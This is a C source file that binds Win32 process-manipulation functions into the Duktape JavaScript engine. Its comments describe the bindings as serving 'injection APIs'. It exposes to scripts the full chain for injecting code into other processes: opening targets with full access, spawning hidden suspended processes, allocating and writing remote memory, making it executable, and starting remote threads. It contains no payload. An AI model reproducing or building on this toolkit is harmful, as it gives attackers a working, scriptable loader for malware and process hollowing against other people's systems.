/*
 * win32_ffi.c - Win32 FFI implementation for Duktape
 *
 * Duktape uses a stack-based API — values are pushed/popped rather than
 * passed as JSValue parameters. All functions follow the pattern:
 *   - Read args from stack with duk_get_*
 *   - Push result with duk_push_*
 *   - Return 1 (one return value on stack) or 0 (undefined)
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <tlhelp32.h>

#include "duktape/duktape.h"
#include "win32_ffi.h"

 /* -------------------------------------------------------------------------
  * Generic x64 call trampoline
  * Calls any Win32 function with up to 8 UINT64 (integer/pointer) args.
  * Works for all Win32 injection APIs — none use floating point args.
  * ------------------------------------------------------------------------- */
typedef UINT64(*GenericFunc)(UINT64, UINT64, UINT64, UINT64,
    UINT64, UINT64, UINT64, UINT64);

static UINT64 generic_call(void* fn, int argc, UINT64* args)
{
    UINT64 a[8] = { 0 };
    int n = argc < 8 ? argc : 8;
    for (int i = 0; i < n; i++) a[i] = args[i];
    return ((GenericFunc)fn)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7]);
}

/* -------------------------------------------------------------------------
 * Stack index -> UINT64
 * Handles: number, Uint8Array/Buffer (passes ptr to backing data), null
 * ------------------------------------------------------------------------- */
static UINT64 duk_get_uint64(duk_context* ctx, duk_idx_t idx)
{
    if (duk_is_null(ctx, idx) || duk_is_undefined(ctx, idx))
        return 0;

    if (duk_is_number(ctx, idx))
        return (UINT64)(INT64)duk_get_number(ctx, idx);

    if (duk_is_buffer_data(ctx, idx)) {
        duk_size_t sz;
        void* p = duk_get_buffer_data(ctx, idx, &sz);
        return (UINT64)(uintptr_t)p;
    }

    if (duk_is_string(ctx, idx)) {
        /* Pass pointer to the internal string data (valid for lifetime of call) */
        return (UINT64)(uintptr_t)duk_get_string(ctx, idx);
    }

    return 0;
}

/* =========================================================================
 * print(str) — basic console output
 * ========================================================================= */
static duk_ret_t js_print(duk_context* ctx)
{
    printf("%s\n", duk_safe_to_string(ctx, 0));
    return 0;
}

/* =========================================================================
 * ffi.open(dllName) -> handle as number
 * ========================================================================= */
static duk_ret_t js_ffi_open(duk_context* ctx)
{
    const char* name = duk_require_string(ctx, 0);
    HMODULE h = LoadLibraryA(name);
    if (!h) {
        duk_error(ctx, DUK_ERR_ERROR, "ffi.open: LoadLibrary('%s') failed (%lu)", name, GetLastError());
    }
    duk_push_number(ctx, (double)(uintptr_t)h);
    return 1;
}

/* =========================================================================
 * ffi.proc(handle, funcName) -> function pointer as number
 * ========================================================================= */
static duk_ret_t js_ffi_proc(duk_context* ctx)
{
    HMODULE h = (HMODULE)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);
    const char* name = duk_require_string(ctx, 1);
    FARPROC fn = GetProcAddress(h, name);
    if (!fn) {
        duk_error(ctx, DUK_ERR_ERROR, "ffi.proc: GetProcAddress('%s') failed (%lu)", name, GetLastError());
    }
    duk_push_number(ctx, (double)(uintptr_t)fn);
    return 1;
}

/* =========================================================================
 * ffi.call(funcPtr, ...args) -> return value as number
 * ========================================================================= */
static duk_ret_t js_ffi_call(duk_context* ctx)
{
    void* fn = (void*)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);

    int nargs = duk_get_top(ctx) - 1;
    UINT64 args[8] = { 0 };
    for (int i = 0; i < nargs && i < 8; i++)
        args[i] = duk_get_uint64(ctx, i + 1);

    UINT64 ret = generic_call(fn, nargs, args);
    duk_push_number(ctx, (double)(INT64)ret);
    return 1;
}

/* =========================================================================
 * Win32.findProcess(name) -> { pid, hProcess }
 * ========================================================================= */
static duk_ret_t js_find_process(duk_context* ctx)
{
    const char* target = duk_require_string(ctx, 0);

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        duk_error(ctx, DUK_ERR_ERROR, "findProcess: snapshot failed (%lu)", GetLastError());

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;

    if (Process32First(snap, &pe)) {
        do {
            char name_noext[MAX_PATH];
            char* dot = strrchr(pe.szExeFile, '.');
            if (dot) {
                size_t n = (size_t)(dot - pe.szExeFile);
                memcpy(name_noext, pe.szExeFile, n);
                name_noext[n] = '\0';
            }
            else {
                strcpy(name_noext, pe.szExeFile);
            }
            if (_stricmp(pe.szExeFile, target) == 0 ||
                _stricmp(name_noext, target) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);

    if (!pid)
        duk_error(ctx, DUK_ERR_ERROR, "findProcess: '%s' not found", target);

    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess)
        duk_error(ctx, DUK_ERR_ERROR, "findProcess: OpenProcess failed (%lu)", GetLastError());

    duk_push_object(ctx);
    duk_push_uint(ctx, pid);
    duk_put_prop_string(ctx, -2, "pid");
    duk_push_number(ctx, (double)(uintptr_t)hProcess);
    duk_put_prop_string(ctx, -2, "hProcess");
    return 1;
}

/* =========================================================================
 * Win32.spawnSuspended(path) -> { pid, hProcess, hThread }
 * ========================================================================= */
static duk_ret_t js_spawn_suspended(duk_context* ctx)
{
    const char* path = duk_require_string(ctx, 0);

    STARTUPINFOA si;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi;
    memset(&pi, 0, sizeof(pi));

    BOOL ok = CreateProcessA(
        path, NULL, NULL, NULL, FALSE,
        CREATE_SUSPENDED | CREATE_NO_WINDOW,
        NULL, NULL, &si, &pi);

    if (!ok)
        duk_error(ctx, DUK_ERR_ERROR, "spawnSuspended: CreateProcess failed (%lu)", GetLastError());

    duk_push_object(ctx);
    duk_push_uint(ctx, pi.dwProcessId);
    duk_put_prop_string(ctx, -2, "pid");
    duk_push_number(ctx, (double)(uintptr_t)pi.hProcess);
    duk_put_prop_string(ctx, -2, "hProcess");
    duk_push_number(ctx, (double)(uintptr_t)pi.hThread);
    duk_put_prop_string(ctx, -2, "hThread");
    return 1;
}

/* =========================================================================
 * Win32.virtualAllocEx(hProcess, size, [type=MEM_COMMIT|MEM_RESERVE], [prot=PAGE_READWRITE])
 * -> allocated address as number
 * ========================================================================= */
static duk_ret_t js_virtual_alloc_ex(duk_context* ctx)
{
    HANDLE  hProcess = (HANDLE)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);
    SIZE_T  size = (SIZE_T)duk_require_number(ctx, 1);
    DWORD   type = duk_get_top(ctx) > 2 ? (DWORD)duk_get_number(ctx, 2) : MEM_COMMIT | MEM_RESERVE;
    DWORD   prot = duk_get_top(ctx) > 3 ? (DWORD)duk_get_number(ctx, 3) : PAGE_READWRITE;

    LPVOID addr = VirtualAllocEx(hProcess, NULL, size, type, prot);
    if (!addr)
        duk_error(ctx, DUK_ERR_ERROR, "virtualAllocEx failed (%lu)", GetLastError());

    duk_push_number(ctx, (double)(uintptr_t)addr);
    return 1;
}

/* =========================================================================
 * Win32.writeMemory(hProcess, addr, Uint8Array) -> bool
 * ========================================================================= */
static duk_ret_t js_write_memory(duk_context* ctx)
{
    HANDLE  hProcess = (HANDLE)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);
    LPVOID  addr = (LPVOID)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 1);

    duk_size_t byte_len = 0;
    void* data = NULL;
    BYTE* tmp = NULL;

    /* Accept Uint8Array / plain buffer */
    if (duk_is_buffer_data(ctx, 2)) {
        data = duk_require_buffer_data(ctx, 2, &byte_len);
    }
    /* Accept plain JS Array */
    else if (duk_is_array(ctx, 2)) {
        byte_len = (duk_size_t)duk_get_length(ctx, 2);
        tmp = (BYTE*)malloc(byte_len);
        if (!tmp) duk_error(ctx, DUK_ERR_ERROR, "writeMemory: out of memory");
        for (duk_size_t i = 0; i < byte_len; i++) {
            duk_get_prop_index(ctx, 2, (duk_uarridx_t)i);
            tmp[i] = (BYTE)duk_get_int(ctx, -1);
            duk_pop(ctx);
        }
        data = tmp;
    }
    else {
        duk_error(ctx, DUK_ERR_TYPE_ERROR, "writeMemory: expected Uint8Array or Array");
    }

    SIZE_T written = 0;
    BOOL ok = WriteProcessMemory(hProcess, addr, data, (SIZE_T)byte_len, &written);
    if (tmp) free(tmp);

    duk_push_boolean(ctx, ok && written == (SIZE_T)byte_len);
    return 1;
}

/* =========================================================================
 * Win32.virtualProtect(hProcess, addr, size, prot) -> bool
 * ========================================================================= */
static duk_ret_t js_virtual_protect(duk_context* ctx)
{
    HANDLE  hProcess = (HANDLE)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);
    LPVOID  addr = (LPVOID)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 1);
    SIZE_T  size = (SIZE_T)duk_require_number(ctx, 2);
    DWORD   prot = (DWORD)duk_require_number(ctx, 3);
    DWORD   old = 0;

    BOOL ok = VirtualProtectEx(hProcess, addr, size, prot, &old);
    duk_push_boolean(ctx, ok);
    return 1;
}

/* =========================================================================
 * Win32.createRemoteThread(hProcess, addr) -> hThread as number
 * ========================================================================= */
static duk_ret_t js_create_remote_thread(duk_context* ctx)
{
    HANDLE  hProcess = (HANDLE)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);
    LPVOID  startAddr = (LPVOID)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 1);
    DWORD   tid = 0;

    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)startAddr,
        NULL, 0, &tid);
    if (!hThread)
        duk_error(ctx, DUK_ERR_ERROR, "createRemoteThread failed (%lu)", GetLastError());

    duk_push_number(ctx, (double)(uintptr_t)hThread);
    return 1;
}

/* =========================================================================
 * Win32.waitForSingleObject(handle, ms) -> DWORD
 * ========================================================================= */
static duk_ret_t js_wait_for_single_object(duk_context* ctx)
{
    HANDLE h = (HANDLE)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);
    DWORD  ms = (DWORD)duk_require_number(ctx, 1);
    duk_push_uint(ctx, WaitForSingleObject(h, ms));
    return 1;
}

/* =========================================================================
 * Win32.closeHandle(handle) -> bool
 * ========================================================================= */
static duk_ret_t js_close_handle(duk_context* ctx)
{
    HANDLE h = (HANDLE)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);
    duk_push_boolean(ctx, CloseHandle(h));
    return 1;
}

/* =========================================================================
 * Win32.resumeThread(hThread) -> suspend count
 * ========================================================================= */
static duk_ret_t js_resume_thread(duk_context* ctx)
{
    HANDLE h = (HANDLE)(uintptr_t)(UINT64)(INT64)duk_require_number(ctx, 0);
    duk_push_int(ctx, (int)ResumeThread(h));
    return 1;
}

/* =========================================================================
 * Win32.sleep(ms)
 * ========================================================================= */
static duk_ret_t js_sleep(duk_context* ctx)
{
    DWORD ms = duk_get_top(ctx) > 0 ? (DWORD)duk_get_number(ctx, 0) : 0;
    Sleep(ms);
    return 0;
}

/* =========================================================================
 * Win32.getLastError() -> DWORD
 * ========================================================================= */
static duk_ret_t js_get_last_error(duk_context* ctx)
{
    duk_push_uint(ctx, GetLastError());
    return 1;
}

/* =========================================================================
 * Registration
 * ========================================================================= */
void js_win32_ffi_init(duk_context* ctx)
{
    /* print() global */
    duk_push_c_function(ctx, js_print, 1);
    duk_put_global_string(ctx, "print");

    /* ffi object */
    duk_push_object(ctx);
    duk_push_c_function(ctx, js_ffi_open, 1); duk_put_prop_string(ctx, -2, "open");
    duk_push_c_function(ctx, js_ffi_proc, 2); duk_put_prop_string(ctx, -2, "proc");
    duk_push_c_function(ctx, js_ffi_call, DUK_VARARGS); duk_put_prop_string(ctx, -2, "call");
    duk_put_global_string(ctx, "ffi");

    /* Win32 object */
    duk_push_object(ctx);

    /* Process */
    duk_push_c_function(ctx, js_find_process, 1); duk_put_prop_string(ctx, -2, "findProcess");
    duk_push_c_function(ctx, js_spawn_suspended, 1); duk_put_prop_string(ctx, -2, "spawnSuspended");

    /* Memory */
    duk_push_c_function(ctx, js_virtual_alloc_ex, DUK_VARARGS); duk_put_prop_string(ctx, -2, "virtualAllocEx");
    duk_push_c_function(ctx, js_write_memory, 3);            duk_put_prop_string(ctx, -2, "writeMemory");
    duk_push_c_function(ctx, js_virtual_protect, 4);            duk_put_prop_string(ctx, -2, "virtualProtect");

    /* Thread */
    duk_push_c_function(ctx, js_create_remote_thread, 2); duk_put_prop_string(ctx, -2, "createRemoteThread");
    duk_push_c_function(ctx, js_wait_for_single_object, 2); duk_put_prop_string(ctx, -2, "waitForSingleObject");
    duk_push_c_function(ctx, js_close_handle, 1); duk_put_prop_string(ctx, -2, "closeHandle");
    duk_push_c_function(ctx, js_resume_thread, 1); duk_put_prop_string(ctx, -2, "resumeThread");

    /* Util */
    duk_push_c_function(ctx, js_sleep, DUK_VARARGS); duk_put_prop_string(ctx, -2, "sleep");
    duk_push_c_function(ctx, js_get_last_error, 0);           duk_put_prop_string(ctx, -2, "getLastError");

    /* Constants */
    duk_push_uint(ctx, MEM_COMMIT);              duk_put_prop_string(ctx, -2, "MEM_COMMIT");
    duk_push_uint(ctx, MEM_RESERVE);             duk_put_prop_string(ctx, -2, "MEM_RESERVE");
    duk_push_uint(ctx, MEM_RELEASE);             duk_put_prop_string(ctx, -2, "MEM_RELEASE");
    duk_push_uint(ctx, PAGE_READWRITE);          duk_put_prop_string(ctx, -2, "PAGE_READWRITE");
    duk_push_uint(ctx, PAGE_EXECUTE_READ);       duk_put_prop_string(ctx, -2, "PAGE_EXECUTE_READ");
    duk_push_uint(ctx, PAGE_EXECUTE_READWRITE);  duk_put_prop_string(ctx, -2, "PAGE_EXECUTE_READWRITE");
    duk_push_uint(ctx, PROCESS_ALL_ACCESS);      duk_put_prop_string(ctx, -2, "PROCESS_ALL_ACCESS");
    duk_push_uint(ctx, INFINITE);                duk_put_prop_string(ctx, -2, "INFINITE");

    duk_put_global_string(ctx, "Win32");
}